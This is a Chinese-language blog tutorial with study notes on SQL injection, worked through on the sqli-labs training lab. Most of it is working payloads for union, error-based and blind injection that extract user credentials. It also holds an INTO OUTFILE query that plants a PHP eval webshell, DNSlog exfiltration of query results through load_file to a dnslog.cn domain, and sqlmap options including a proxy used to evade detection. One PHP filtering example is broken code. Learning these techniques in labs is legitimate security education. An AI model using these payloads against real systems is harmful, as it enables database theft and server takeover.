---
title: "SQL 注入：从原理到实战的完整笔记"
description: "从 SQL 基础、注入位置与分类出发，系统整理联合注入、报错注入、盲注、请求头注入、绕过与防御实践。"
slug: "sql-injection-guide"
category: "网络安全"
pubDate: 2026-11-28T23:40:00+08:00
updatedDate: 2026-11-28T23:40:00+08:00
tags: ["SQL注入", "Web安全", "SQL", "渗透测试"]
featured: true
draft: false
cover: "/images/blog/security-grid.png"
coverAlt: "SQL 注入与网络安全防护示意图"
---

## SQL基础

SQL（Structured Query Language，结构化查询语言）用于查询、插入、更新和管理关系型数据库中的数据。理解 `SELECT`、`WHERE`、`UNION`、子查询、聚合函数和字符串函数，是分析 SQL 注入的前提。

## 什么是SQL注入漏洞？

SQL 注入（SQL Injection）是一种通过向应用程序的输入字段插入恶意 SQL 代码，从而操控后端数据库执行攻击者指定的 SQL 语句的攻击方式。攻击者可以利用此漏洞绕过身份验证、窃取敏感数据、篡改或删除数据，甚至控制整个系统。

## SQL注入的原理

利用用户输入拼接到SQL中执行，输出不同导致返回结果不同，用户输入内容没有结果完美处理，从而构造SQL语句，将构造的SQL语句带入到数据库中执行，导致SQL注入漏洞

## SQL注入可能存在的位置

sql注入漏洞出现位置存在于用户可控输入范围
用户输入位置由以下内容组成：
1、URL提交的参数
2、HTTP请求主体（post提交的数据）
3、HTTP请求头（User-Agent、Referer、Cookie等)

## SQL注入的分类

### 数字型

select * from articles where id = 1
select * from articles where id = (1)

SQL语句中（）不代表实际含义，只作为一个分组处理

### 字符型：逃逸引号，闭合引号

select * from articles where id ='1'
select * from articles where id ="1"

> 💡 如果是数字型执行?id=1 and 1=2因为是数字型and可以被执行所以查询会为空或者报错
> 如果是字符型执行?id=’1 and 1=2’因为是字符型有闭合and被当成字符串了，所以无法执行，需要把闭合给绕过写在闭合外面and才能执行

## SQL注入利用技术分类

- union联合注入
- 报错注入
- 布尔盲注
- 延时盲注

## information_schema数据库（目录）

`information_schema` 不存储实际业务数据，而是通过一系列**只读 视图**（非物理表）记录了数据库系统的结构信息，方便用户可以像查询普通表一样查询这些视图，快速获取：

- 所有数据库的名称、表名、列名
- 表的结构（字段类型、长度、约束）
- 索引、权限、字符集等系统信息

这个表中包含了我们所需要的两个数据表名，用来知道tables、columns的名称

![SQL 注入知识笔记截图 1](https://pub-f529f9c461474f1e94742beae87692b5.r2.dev/blog/sql-injection/sql-injection-01.png)

## group_concat()查询的数据放到一行显示

功能：将分组组内的多个值拼接成一个字符串，显示在同一行里

## substring()字符串截取

当需要查询的数据过长（例如某些报错函数的长度限制，如 `updatexml()` 和 `extractvalue()` 最多返回 32 个字符）时，`substring()` 可以分段获取完整信息。

```sql
--语法
substring(字符串, 起始位置, 截取长度)
--字符串：写入查询的语句
--起始位置：是从第几位开始截取（1-based 索引，即第一个字符位置为 1）
--截取长度：可选参数，指定截取的字符数（不填则默认截取到字符串末尾）
```

```sql
--示例
?id=1' union select 1,2,extractvalue(1,concat(0x7e,substring((select group_concat(username,'~',password) from users),1,30)))--+
```

## substr()字符截截取对比

用于**从目标字符串中按位置提取单个字符或子串**，配合比较函数（如 `ascii()`、`ord()`）实现数据的逐字符猜解。

MySQL 中 `substr()` 有两种常用格式（功能完全相同）

```sql
--语法
--格式1
substr(字符串， 起始位置， 截取长度)

--格式2
substr(字符串 from 起始位置 from 截取长度)
```

- **字符串**：可以是直接的字符串（如 `'abcdef'`）、字段名（如 `username`）或子查询结果（如 `(select password from users)`）
- **起始位置**：从第几位开始截取（**1-based 索引**，即第一个字符位置为 1，而非 0）
- **截取长度**：可选参数，指定截取的字符数（不填则默认截取到字符串末尾）

## concat_ws()拼接字符

```sql
语法：
concat_ws(分隔符, 字符串1, 字符串2, ...)
```

- **作用**：将多个字符串用指定的 “分隔符” 连接起来。
- **参数说明**：
    - 第一个参数：**分隔符**（如 `'~'`、`','` 等，用于分隔后续字符串）。
    - 后续参数：需要拼接的字符串（可以是直接值、字段名或子查询结果）。

## 注入流程

1. 查找注入点
2. 判断是字符型还是数字型注入
3. 如果是字符型，找到他的闭合方式
4. 判断查询列数，使用二分法
5. 查询回显位置，让回显位显示为我们注入查询到的数据
6. 有WAF就使用绕过姿势看是否能绕过
7. 使用select语句，查询数据库名
8. 使用select语句，查询所有表名
9. 使用select语句，查询所有列名
10. 查询所有用户名和密码

## union联合注入

union原本用途是合并两个两个或多个`SELECT`查询的结果集，要求：

1. 前后两个查询的**列数必须相同**（否则会报错）
2. 对应列的数据类型需兼容

原理：在SQL语句中查询数据时，使用select相关语句与where条件子句筛选符合条件的记录

注意：union联合查询注入利用只适合用于页面中有返回结果的SQL语句查询，union联合注入必须要知道当前数据表的列数有多少

### 1.确定数字型还是字符型

输入‘号判断是否存在注入点，如果报错则存在注入点

```php
?id=1'
```

也可以使用and语句判断

```php
?id=1 and 1=1可以正常显示
?id=1 and 1=2不能正常显示则判断为数字型
```

### 2.查询列数

```sql
--使用group by查询有多少列数
--例如当前数据表有3列，使用by 3就不会报错，使用by 4会报错，那就是有3列
?id=1' group by 3--+
```

```sql
--使用order by查询列数
--与上面一样，数据表有3列，使用by 3就不会报错，by 4报错，那数据表就有3列
?id=1' order by 3--+
```

```sql
--使用select查询列数
--数据表有3列
--如果是1,2,3,4这样就会报错，也能查到列数
?id=1 union select 1,2,3--+
```

### 3.查找回显位

```sql
--将前面的参数改成不存在的值，再后面跟上union
--只有前面查询不出东西，后面联合注入才能回显出来
?id=-1' union select 1,2,3--+
```

### 4.查询库名

database()是查询当前数据库名

```sql
?id=0 union select 1,database(),3--+
```

### 5.查询表名

查询靶机的所有表名，使用information_schema这个数据库

```sql
?id=0 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema='security'--+
```

也可以使用（）优先查询表名

```sql
--步骤大致与上面一样，但是这个优先让sql查询我们要查询的表名
?id=0 union select 1,(select group_concat(table_name) from information_schema.tables where table_schema='security'),3--+
```

也可以省略掉上一步获取靶机数据库库名的，进行查询表名

```sql
--这个操作实际上就是用databas()是查询当前数据库名,
--这个步骤集合到查询表名的操作
?id=0 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()--+
```

### 6.查询列名

常识判读所需要的表名为username和password

```sql
--这条是筛选出当前所有表的列名
?id=0 union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database()--+
```

```sql
--过滤数据出名字是users的列名
http://sql:4487/Less-1/?id=0' union select 1,group_concat(column_name),3 from information_schema.columns where table_schema='security' and table_name='users'--+
```

### 7.查询所有用户名和密码

grouo_concat里面不能使用*号

```sql
?id=0 union select 1,group_concat(username,password),2 from users--+
```

```sql
--也可以使用单个查询
?id=0 union select 1,id,3 from users--+
?id=0 union select 1,password,3 from users--+
```

## 报错注入

### 报错注入原理

数据库在执行错误的 SQL 语句时，会返回包含错误原因的信息。若构造的 SQL 语句中包含需要查询的敏感数据（如`user()`、`database()`、表名等），且这些数据被卷入错误逻辑中，数据库可能会在错误信息中 “意外泄露” 这些数据。

例如：通过函数强制触发类型转换错误、格式错误或逻辑错误，让数据库在报错时将查询结果作为错误信息的一部分返回。

### 什么是报错注入

> 💡 报错注入就是页面能执行语句但不回显内容，且输入的语句有问题时会显示报错信息出来，这就可以利用报错的信息来作为回显的框架，报错注入所使用的语句就是一个框架，在框架里面套着正常写入我们要查询的语句，利用这个能报错回显信息的框架把我们要查询的语句给回显出来
> 报错注入的 “框架” 本质是**能触发报错并泄露参数内容的函数结构**

报错注入是 SQL 注入中一种高效的信息获取技术，核心原理是**通过构造恶意 SQL 语句触发数据库错误，利用错误信息泄露敏感数据**（如用户名、密码、表名、字段名等）。当目标页面会显示数据库错误信息时，这种方法能快速获取关键信息，无需盲注猜解。

![SQL 注入知识笔记截图 7](https://pub-f529f9c461474f1e94742beae87692b5.r2.dev/blog/sql-injection/sql-injection-07.png)

### 报错注入的函数

1. floor()
2. extractValue()
3. updateXml()
4. exp()
5. geometryCollection()
6. polygon()
7. multipoint()
8. multlinestring()
9. multpolygon()
10. linestring()

### extractvalue()

> 💡 语法：extractvalue(XML_document, XPath_string);
> 第一个参数：XML_document是string格式，为XML文档对象的名称、
>
> 第二个参数：XPath_string(Xpath格式的字符串)
>
> 作用：从目标XML中返回包含所查询值的字符串
>
> 能够注入是因为，当xpath不符合语法时，该语句会报错 XPATH syntax error：（注入的信息），所以可以将查询的信息放在xpath中，通过报错回显出来

将第二个参数格式符写错，就会返回报错信息

函数里的第一个参数内容可以随便写，只要第二个参数能让其报错就可以

> 💡 concat（）是这个函数是将内容进行拼接，即（1，2，3）会被拼接成123

```sql
--可以使用union进行报错
--0x7e转化后是~号，查询数据库名
?id=100' union select extractvalue(1,concat(0x7e,(select database()))),3--+
```

```sql
--也可以使用and进行报
?id=100' and 1=extractvalue(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database())))--+
```

**注意：报错注入extractvalue和updateXml()默认只能返回32个字符串，如果查询到的数据一多就会显示不全**

这个时候就需要使用substring()这个函数来进行分段回显

```sql
--示例
?id=1' union select 1,2,extractvalue(1,concat(0x7e,substring((select group_concat(username,'~',password) from users),1,30)))--+
```

### 注入的流程语句

注入的payload与联合注入大致一样，只是需要在语句外套一层报错框架让其能回显出来

下面使用and进行演示

```sql
--查询数据库名
http://sql:4487/Less-5/?id=1' and 1=extractvalue(1,concat(0x7e,(select database())))--+
--得到数据库名：security
```

```sql
--查询数据表名
http://sql:4487/Less-5/?id=100' and 1=extractvalue(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security')))--+
--得到所有表名：emails,referers,uagents,users
```

```sql
--查询users表的所有列名
http://sql:4487/Less-5/?id=100' and 1=extractvalue(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_schema='security' and table_name='users')))--+
--得到列名：id,username,password
```

```sql
--查询users表的所有用户名和密码
--这里引入substring()，1，30  31，61
http://sql:4487/Less-5/?id=100' and 1=extractvalue(1,concat(0x7e,substring((select group_concat(username,'~',password) from users),1,30)))--+

--得到用户名和密码：Dumb~Dumb,Angelina~I-kill-you,Dummy~p@ssword,secure~crappy,
--stupid~stupidity,superman~genious
```

### updatexml()

> 💡 语法：updatexml（XML_document, XPath_string, new_value）
> 第一个参数：XML_document是string格式，为XML文档对象的名称
> 第二个参数：XPath_string是路径，XPath格式的字符串
> 第三个参数：new_value,string格式，替换查找到的符合条件的数据
>
> 示例：updatexml(1,concat(’~’,(查询的语句)),3)

### updatexml报错原理

同extractvalue()差不多，输入错误的第二个参数，即更改路径的符合，导致函数能报错出信息

```sql
--正常语句
select updatexml(doc, '/book/auther', '1') from xml;

--报错语句
select updatexml(doc, '~book/auther', '1') from xml;
```

```sql
--报错的格式
updatexml(1, 查询的payload, 3)

--示例
?id=1' and 1=updatexml(1,concat('~',(select group_concat(table_name) from information_schema.tables where table_schema=database())),3)--+
```

### floor()

floor报错注入也可以称为group by报错注入，还可以归属为主键报错注入

### 涉及到的函数

`rand()` ：随机返回0~1间的小数

`floor()` ：小数向下取整数

`concat_ws()` ：将括号内的数据用第一个字段连接起来

`group by` ：分组语句，常用于结合统计函数，根据一个或多个列，对结果集进行分组

`as` ：别名

`count()` ：汇总统计数量

`limit` ：显示指定行数

```sql
--示例
?id=0' union select 1,count(*),concat_ws('~',(select concat(username,':',password) from users limit 0,1),floor(rand(0)*2)) as a from information_schema.tables group by a--+
```

> 💡 ?id=0' union select 1,count(*),concat_ws('~',**(select concat(username,':',password) from users limit 2,1)**,floor(rand(0)*2)) as a from information_schema.tables group by a--+
> 只需要修改红色字的地方即可，写入我们要插入的语句
>
> 意思：数据表有3列，使用union查询先把列数对齐，因为有3列所以需要一个1来填充，count(*)是统计数量，让group by能生成一个临时表，concat_ws是拼接带出我们查询的信息，它的第一个参数是拼接的连接符，后面参数是我们要让它拼接的东西，第二个参数就是我们需要查询的语句，第三个floor(rand(0)*2)的意思是rand在0到2之间随机生成一个浮点数，floor让其随机生成的浮点数限制在0和1这两个值上，增加冲突概率。as s是concat_ws查询后的结果别名，information_schema.tables这个是为了让随机生成的数能多一些，只要找一个行数多的表，group by a对concat_ws进行分组，并与floor造成冲突导致报错产生

### 关于floor报错原理的思考

> 💡 floor报错是正常插入临时表时，主键相同就会加一，第一执行时如果没有这个主键就会标记为需要插入键值，但floor报错会执行两次运算才会插入进去，第一次计算是正常没有的键值，会进行标记要插入键值，但第二次运算时是变成了临时表里已经有的key值，两次运行完，第一次是没有key值所以标记成是空白的要插入进去，第二次是key值被修改了，但没有检查刷新查询临时表是否有这个key值，只携带了第一次的标记，所以两次运行完，一插入数据就导致冲突了，数据无法处理就报错了
> 插入查询数据是需要带出来的信息，floor和group by这两个数据是让其报错的原因，再用拼接函数concat_ws()把查询的信息一起带出来，例如：concat(1,2,3)，其中1是拼接参数，2是我们要查询的信息，3是floor函数用来抱错用的

count(*)让group by能生成临时的表，因为有floor(rand(0)*2)这个函数存在，所以统计分类的只有0和1这两个，floor与能让rand()从随机浮点数变成只能取0，1这两个值，为什么需要把值固定下来呢，是因为需要增加key值冲突的概率，把键值固定在0，1就只需要很短的运算就会造成冲突，如果只用rand()那就只能生成随机不一样的数，这样每个数值都不同就无法造成冲突报错

select后面出现1是因为数据表里有3列，union语句的使用是列数需要一致，不然会无法执行导致直接报错，所以需要随便输入个值比如1来填充一列位置，后面两列才我们需要起到作用的部分

> 💡 AI的补充：
> `count(*)` 是聚合函数，`group by` 必须配合聚合函数（如 `count`、`sum` 等）才能触发 “分组统计” 逻辑，进而创建临时表存储分组结果（键值 + 计数）。没有聚合函数，`group by` 可能不会生成临时表，冲突也就无法触发。
>
> `information_schema.tables` 存储了数据库中所有表的信息，行数足够多（通常几十到几百行），能保证 `group by` 在处理时需要多次分组，从而触发足够多的 `rand()` 计算，提高冲突概率。如果表行数太少（如只有 1-2 行），可能无法触发冲突。

### 注入流程

```sql
--查询数据库名
http://sql:4487/Less-5/?id=1' union select 1,count(*),concat_ws('~',(select database()),floor(rand(0)*2))as a from information_schema.tables group by a--+
得--得到数据库名：security
```

```sql
--查询数据表名
Less-5/?id=1' union select 1,count(*),concat_ws('~',(select group_concat(table_name) from information_schema.tables where table_schema='security'),floor(rand(0)*2))as a from information_schema.tables group by a--+
--得到数据表名：emails,referers,uagents,users
```

```sql
--查询users表的列名
http://sql:4487/Less-5/?id=1' union select 1,count(*),concat_ws('~',(select group_concat(column_name) from information_schema.columns where table_schema='security' and table_name='users'),floor(rand(0)*2))as a from information_schema.tables group by a--+
---得到列名：id,username,password
```

```sql
--查询用户名和密码
--这里使用limit来一行一行回显数据，limit x 1只需要把x从0开始叠加，就能得到每行数据
--这里要使用concat，不能使用group_concat，不然会跟limit冲突
http://sql:4487/Less-5/?id=1' union select 1,count(*),concat_ws('~',(select concat(username,':',password) from users limit 0,1),floor(rand(0)*2))as a from information_schema.tables group by a--+
```

## 什么是盲注

页面没有报错回显，不知道数据具体返回值的情况下，对数据库中的内容进行猜解，实现sql注入

> 💡 **盲注就是通过比较函数，让页面出现错误或者时间延时显示来推断数据内容是否存在或者正确**
> ascii码只能比较一个字符，不能将多个字符转成ascii码，所以需要使用substring()或者substr()来一个个对比数据名称的大小
>
> 通过比较大小来判断出字符是多少，使用二分法来快速定位字符

盲注分类：布尔盲注、时间盲注、报错盲注

## 布尔盲注

布尔盲注：web页面只返回True真，False假两种类型。利用页面返回不同，逐个猜解数据

例如：当注入语句为真时，会回显正常。

```sql
--True真
http://sql:4487/Less-8/?id=1' and 1=1--+
```

![SQL 注入知识笔记截图 2](https://pub-f529f9c461474f1e94742beae87692b5.r2.dev/blog/sql-injection/sql-injection-02.png)

```sql
--False假
http://sql:4487/Less-8/?id=1' and 1=2--+
```

![SQL 注入知识笔记截图 3](https://pub-f529f9c461474f1e94742beae87692b5.r2.dev/blog/sql-injection/sql-injection-03.png)

### 布尔盲注涉及到的函数

`Ascii()` ：ascii美国信息交换标准代码，可以把字面转换为对应的数字

`ord()` ：MySQL 中可以处理多字节字符，返回字符的 **Unicode 编码值**（十进制），适合中文字符的对比。

`length()` ：获取数据名的长度
`substr()` ：substr((),1 ,1)查询到的数据显示多少个字符，进行对比

`limit x x` ：筛选查询第几行

比较运算符：= ，> , < , >= , <=
逻辑组合运算符：and , or , not

### 基本注入语句

```sql
?id=1' and ascii(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1))>100--+
/*此次没有使用group_concat函数
	而是使用limit 0，1  从第0行开始显示1行
	从结果的第一行数据依次查询对比
	limit查询第一行数据，substr查询第一行数据里的第一个字符
*/
```

### 注入流程

**以sqli-labs第8关举例**

**判断是字符型还是数字型注入**

```sql
--and 1=1回显正常，判断为字符型
http://sql:4487/Less-8/?id=1 and 1=2
```

**如果是字符型，找到他的闭合方式**

```sql
--闭合方式为1'
http://sql:4487/Less-8/?id=1'
```

**查询回显位置，让回显位显示为我们注入查询到的数据**

```sql
回显位是页面的正常或者异常。根据字符一个个判断查询数据
```

**查询数据库名、查表名、查列名**

判断数据库名的长度

```sql
--使用length判断数据库名的长度
--使用下面的二分法还有比较来快速确定字符长度，得到字符长度为8
http://sql:4487/Less-8/?id=1' and length(database())=8--+
```

使用二分法，用>=或者<=来快速分类字符大概的值
这里使用>=，如果字符值大于等于我写的值就正常回显，如果小于就显示异常

```sql
-->=110回显正常
http://sql:4487/Less-8/?id=1' and ascii(substr((select database()),1,1))>=110--+

-->=120回显异常，所以锁定范围在110到120之间
http://sql:4487/Less-8/?id=1' and ascii(substr((select database()),1,1))>=120--+
```

使用二分法进一步确定范围，用=等于号去确定值

再对比ascii码表，来确定值对应的字符是什么

```sql
--判断出数据库名的第一个字符的ascii码为115，对比ascii码表115为s
--得到第一个字符为s
http://sql:4487/Less-8/?id=1' and ascii(substr((select database()),1,1))=115--+
http://sql:4487/Less-8/?id=1' and ascii(substr((select database()),2,1))=101--+
http://sql:4487/Less-8/?id=1' and ascii(substr((select database()),3,1))=99--+
http://sql:4487/Less-8/?id=1' and ascii(substr((select database()),4,1))=117--+
http://sql:4487/Less-8/?id=1' and ascii(substr((select database()),5,1))=114--+
http://sql:4487/Less-8/?id=1' and ascii(substr((select database()),6,1))=105--+
http://sql:4487/Less-8/?id=1' and ascii(substr((select database()),7,1))=116--+
http://sql:4487/Less-8/?id=1' and ascii(substr((select database()),8,1))=121--+
--得到数据库名为：security
```

**查询用户名与密码**

```sql
--步骤大致与上面相同，只需要引入limit来进行每行数据查询
http://sql:4487/Less-8/?id=1' and ascii(substr((select username from users limit 0,1),1,1))=68--+
http://sql:4487/Less-8/?id=1' and ascii(substr((select username from users limit 0,1),2,1))=117--+
http://sql:4487/Less-8/?id=1' and ascii(substr((select username from users limit 0,1),3,1))=109--+
http://sql:4487/Less-8/?id=1' and ascii(substr((select username from users limit 0,1),4,1))=98--+
--得到usernam列的第一行的值：Dumb
```

> 💡 盲注还是适合写自动化程序来查数据，真的太废时间了一个个查的话，效率低死

## 时间盲注

时间盲注（Time-based Blind SQL Injection）是 SQL 注入的一种特殊形式，主要用于**页面无任何显式反馈**（如无论查询结果为真 / 假，页面都显示相同内容，不报错、无差异）的场景。它通过**人为制造时间延迟**，将数据库查询的逻辑结果（真 / 假）转化为 “页面响应时间的差异”，从而间接猜解数据。

### 原理

时间盲注的核心是利用 **`sleep(n)`** **函数**（或数据库中的同类延迟函数）与条件判断结合，让数据库在 “条件为真” 时延迟响应，“条件为假” 时正常响应。通过观察页面加载时间，反推条件是否成立。

> 💡 利用sleep()这个语句来判断查询条件的真/假，也就是把页面显示返回变成了是否延时来判断

### 涉及的函数

`sleep(n)` ：MySQL 中的延迟函数，使查询暂停 `n` 秒（`n` 为整数）。
**`if(condition, a, b)`**：条件判断函数，若 `condition` 为真则执行 `a`，否则执行 `b`。

### 基本注入语句

```sql
?id=1' and if((ascii(substr((select database()),1,1)))>100,sleep(3),sleep(0))--+
--意思：如果数据库名第一个字符的ascii码大于100，就执行延时3秒，如果不大于就立刻执行语句
```

### 注入流程

**Less-9：时间盲注**

## 文件上传注入

“SQL 文件上传注入” 是指攻击者通过构造恶意的 `.sql` 格式文件，利用网站的文件上传功能（尤其是支持数据库备份 / 恢复、数据导入的功能）将文件上传至服务器，当服务器执行该 `.sql` 文件中的 SQL 语句时，恶意代码被触发，从而实现注入攻击的场景。这种攻击本质是**将 SQL 注入 payload 嵌入合法文件载体（.sql 文件），借助服务器对文件的信任执行恶意操作**，属于文件上传漏洞与 SQL 注入的结合利用。

### 利用场景

网站若提供以下功能，可能存在 SQL 文件上传注入风险：

- 数据库备份恢复功能（允许上传 `.sql` 文件恢复数据）；
- 数据导入功能（如导入用户数据、商品数据的 `.sql` 文件）；
- 第三方插件 / 模块的文件上传接口（未严格限制 `.sql` 文件或未过滤内容）。

### **利用条件**

SQL 文件上传注入成功需满足以下条件：

1. **文件上传允许** **`.sql`** **格式**：服务器未禁止 `.sql` 文件上传（如未在白名单中排除，或黑名单未覆盖）。
2. **服务器会执行** **`.sql`** **文件内容**：上传后文件被直接用于数据库导入 / 恢复，而非仅存储不执行。
3. **内容未被过滤**：服务器未对 `.sql` 文件中的危险 SQL 命令（如 `DROP`、`ALTER`、`INTO OUTFILE`、`INSERT` 到管理员表等）进行检测和拦截。
4. **数据库用户权限足够**：执行 `.sql` 文件的数据库用户需有对应权限（如删除表需 `DROP` 权限，写文件需 `FILE` 权限，插入管理员需 `INSERT` 权限）。

![SQL 注入知识笔记截图 4](https://pub-f529f9c461474f1e94742beae87692b5.r2.dev/blog/sql-injection/sql-injection-04.png)

### 注入语句

```sql
?id=-1')) union select 1,写入一句话木马,3 into oufile "写入的路径"--+

--示例
?id=-1')) union select 1,"<?php @eval($_POST['123']);?>",3 into outfile "D:/phpStudy_64/phpstudy_pro/WWW/sqli/Less-7/123.php"--+
```

![SQL 注入知识笔记截图 5](https://pub-f529f9c461474f1e94742beae87692b5.r2.dev/blog/sql-injection/sql-injection-05.png)

检查是否可以文件上传注入语句

```sql
show variables like '%secure%';
如果查询到secure_file_priv NULL
就找到mysql的my.ini文件，在里面的[mysqld]下面添加secure_file_priv = ""这条语句
再重启mysql就能进行文件上传注入
```

使用webshell连接工具，连接成功

![SQL 注入知识笔记截图 6](https://pub-f529f9c461474f1e94742beae87692b5.r2.dev/blog/sql-injection/sql-injection-06.png)

## DNSlog注入

### 什么是dnslog

DNSLog 注入是一种利用 DNS 解析日志来获取盲注信息的高级注入技术，特别适用于**无显式回显**且**时间盲注难以判断**（如延迟不稳定、WAF 拦截 sleep 函数）的场景。它通过将数据库查询结果编码为域名，触发 DNS 解析请求，再通过查看 DNS 日志获取解析记录，从而间接获取注入数据。

### 原理

1. **DNS 解析的特性**：当访问一个域名（如 `xxx.xxx.dnslog.cn`）时，本地 DNS 服务器会向上级服务器查询该域名的 IP，这个查询过程会被记录在 DNS 日志平台（如 `dnslog.cn`）中。
2. **数据外带**：在 SQL 注入中，将查询结果（如数据库名、用户名）拼接成一个子域名，构造形如 `[查询结果].xxx.dnslog.cn` 的域名，让数据库执行包含该域名的语句（如通过 `load_file()` 函数访问该域名），触发 DNS 解析。
3. **日志查看**：通过 DNS 日志平台查看解析记录，即可获取拼接在域名中的查询结果。

> 💡 DNSlog注入就是将我们要查询的数据，利用dns解析将语句带入进去查询后，并利用解析后返回的域名信息将查询的语句一起拼接进行外带
> 就是回显位变成了在域名前面，不显示在数据页面，回显被带出到了外面的DNS日志记录上

**注意：dnslog能进行利用的前提条件需要sql开启了文件上传读取的功能**

```sql
show variables like '%secure%';
如果查询到secure_file_priv NULL
就找到mysql的my.ini文件，在里面的[mysqld]下面添加secure_file_priv = ""这条语句
再重启mysql就能进行文件上传注入
```

### 基本语句

> 💡 接收外带信息的网站[http://www.dnslog.cn/](http://www.dnslog.cn/)

```sql
?id=1' and (select load_file(concat("//",2,3)))--+
--参数1：触发dns解析的斜杠，服务器在Linux就是//，服务器在windows就是\\\\
--参数2：需要插入查询的语句
--参数3：构建的dns域名，域名拼接前面要加一个.  或者多加一个点的参数进行拼接

?id=1" and (select load_file(concat("\\\\",(select database()),".a1wybi.dnslog.cn/aa.txt")))--+
```

### 注入流程

**Less-10：DNSlog 注入**

## POST提交注入

### POST提交

POST 提交注入是指攻击者通过在 **POST 请求参数** 中注入恶意 SQL 语句，利用服务器对用户输入过滤不严格的漏洞，实现对数据库的非法操作。与 GET 注入（参数在 URL 中）不同，POST 注入的参数隐藏在请求体中，更隐蔽，但核心原理和注入逻辑与 GET 注入一致。

### GET与POST提交区别

1. get提交可以被缓存，post提交不会
2. get提交参数会保留在浏览器的历史记录里，post提交不会
3. get提交可以被收藏为书签，post提交不会
4. get提交有长度限制，最长2048个字符；post提没有长度要求，不只可以使用ASCII字符，还可以使用二进制数据

### POST注入场景

- 登录表单（`username`、`password` 参数）；
- 注册表单（`email`、`nickname` 等用户信息参数）；
- 搜索框、评论区、数据提交接口等使用 POST 方式传递参数的功能。

这些场景的共同特点是：用户输入通过 POST 请求体发送到服务器，服务器未对输入进行严格过滤，直接拼接进 SQL 语句执行。

### 注入语句

```sql
--万能密码
' or 1=1--+

--判断字段数
' or 1=1 order by3--+
```

**Less-11：POST 注入**

## 报头注入

### 什么是报头注入

报头注入（HTTP Header Injection）是指攻击者通过修改HTTP请求头中的字段（如User-Agent、Referer、Cookie等）注入恶意内容，从而绕过安全机制或获取敏感信息。攻击者通常利用未正确过滤或转义用户输入的情况，通过注入特殊字符（如换行符、特殊符号等）来修改响应头的内容，进而实现攻击目的。

> 💡 页面看不到明显变化，找不到注入点时，可以尝试报头注入
> 如果用户的ip地址被写入数据库，就会涉及insert语句，有可能有注入风险。
>
> post注入时，万能密码admin’ or 1=1无法绕过验证，用户名无法注入

### 利用场景

- **User-Agent注入**：攻击者通过修改User-Agent字段注入恶意内容，例如使用类似“' or udatexml(1,concat('#',(select database(),0),'','')#”的语句进行注入，用于绕过安全验证。
- **Referer注入**：通过修改Referer字段注入恶意内容，例如使用类似“' or udatexml(1,concat('#',(select database()),0),'','')#”的语句进行注入。
- **Cookie注入**：攻击者通过修改Cookie字段注入恶意内容，以绕过身份验证或执行恶意操作。
- **X-Forwarded-For注入**：攻击者通过修改X-Forwarded-For字段注入恶意内容，以绕过IP地址验证。

### User-Agent注入

User-Agent 是 HTTP 协议中的一部分，**用于标识发起请求的客户端软件、操作系统、设备类型、浏览器类型和版本等信息 。**它是一个请求头字段，通常包含在 HTTP 请求中，用于向服务器发送客户端的信息，以便服务器能够根据这些信息提供不同的服务或进行统计分析 。例如，服务器可以通过 User-Agent 判断用户使用的浏览器类型、操作系统等信息，从而调整页面显示或进行用户行为分析 。

常见用途：限制打开软件，浏览器，以及上网行为管理等

![SQL 注入知识笔记截图 8](https://pub-f529f9c461474f1e94742beae87692b5.r2.dev/blog/sql-injection/sql-injection-08.png)

```sql
--代码分析
echo '<font color= "#FFFF00" font size = 3 >';
			$insert="INSERT INTO `security`.`uagents` (`uagent`, `ip_address`, `username`) VALUES ('$uagent', '$IP', $uname)";
			mysql_query($insert);
```

### 注入流程

**Less-18：User-Agent 头注入**

### Referer注入

“Referer”是HTTP请求头的一部分，用于指示请求的来源页面。当浏览器向服务器发送请求时，会包含“Referer”字段，以告知服务器用户是从哪个页面链接过来的。例如，当用户点击一个链接时，服务器可以通过“Referer”字段了解用户是从哪个页面跳转过来的。

### 攻击原理

- **注入点**：攻击者可以通过修改“Referer”字段，将恶意的SQL代码注入到服务器中。例如，攻击者可以在“Referer”字段中注入SQL注入语句，如 `' or 1=1`，从而绕过身份验证或获取敏感数据。
- **盲注与显错注入**：攻击者可以通过“Referer”字段进行盲注或显错注入，通过观察服务器的响应来获取数据库信息。

### 注入流程

**Less-19：Referer 注入**

### Cookie注入

### 什么是cookie

cookie类似一种临时身份证，某些网站为了辨别用户身份，进行Session跟踪而存储再用户本地终端上的数据（通常经过加密），由用户客户端计算机暂时或永久保存的信息

暂时记录用户个人信息，且可以保存在客户机上

```sql
--源代码
echo " Your Cookie is deleted";
				setcookie('uname', $row1['username'], time()-3600);
				header ('Location: index.php');
		echo '</font></center></br>';
```

### 函数setcookie(name,value,expire,path,domain,secure)

- **name：必需，规定cookie的名称**
- **value：必需，规定cookie的值**
- **expire：可选，规定cookie的有效期**
- **path：可选，规定cookie的服务器路径**
- **domain：可选，规定cookie的域名**
- **secure：可选，规定是否通过安全的https连接传输cookie**

cookie生成后在有效期内再次刷新页面，客户端向数据库服务器发送cookie进行验证，不需要再次输入用户名密码，且提交值$cookie不再进行check——input验证

### 注入流程

**Less-20：Cookie 注入**

## 绕过

### PHP中常用过滤函数

```sql
str_replace(find,replace,string,count)
--参数find：，必需，规定要查找的值
--参数replace：必需，规定替换find中的值
--参数string：必需，规定被搜索的字符串
--参数count：可选。对替换数进行计数的变量
```

```php
#示例
<?php
    $arr = array('union','baenchmark','sleep','floor');
    $sql = 'seelct * from admin where id =1 union select 1,2,3,4';
    $sql = str_repeat($arr,' ',$sql, $count);
    echo $sql;
    echo $count;
?>
```

## SQLmap

> 💡 在使用 sqlmap 时，命令的结构相对灵活，大多数参数（选项）的前后顺序**不影响**程序的执行逻辑。sqlmap 会自动解析你提供的参数，无论它们是放在 URL 前面还是后面（只要符合基本的命令行语法）。

```javascript
常用的命令

-u "目标url"
指定目标

-r "yourname.txt"
创建一个txt，将post请求的数据包放置进去，进行测试
数据包内也可以添加*号进行指定参数测试

--batch
自动选择yes

--data="id=1"
POST请求提交数据
指定参数测试，在要指定的参数后面添加*，会测试该参数

获取所有数据库名
--dbs

获取当前数据库名
--current-db

-D
指定数据库

-T
指定数据库表

-C
指定数据列

--tables
猜解数据表名

--columns
猜解数据列名

--dump
获取数据

--is-dba
查询当前数据库是否为管理员权限，True与False

--proxy=http://127.0.0.1:8080   地址要修改为代理地址
设置代理，防止注入被发现
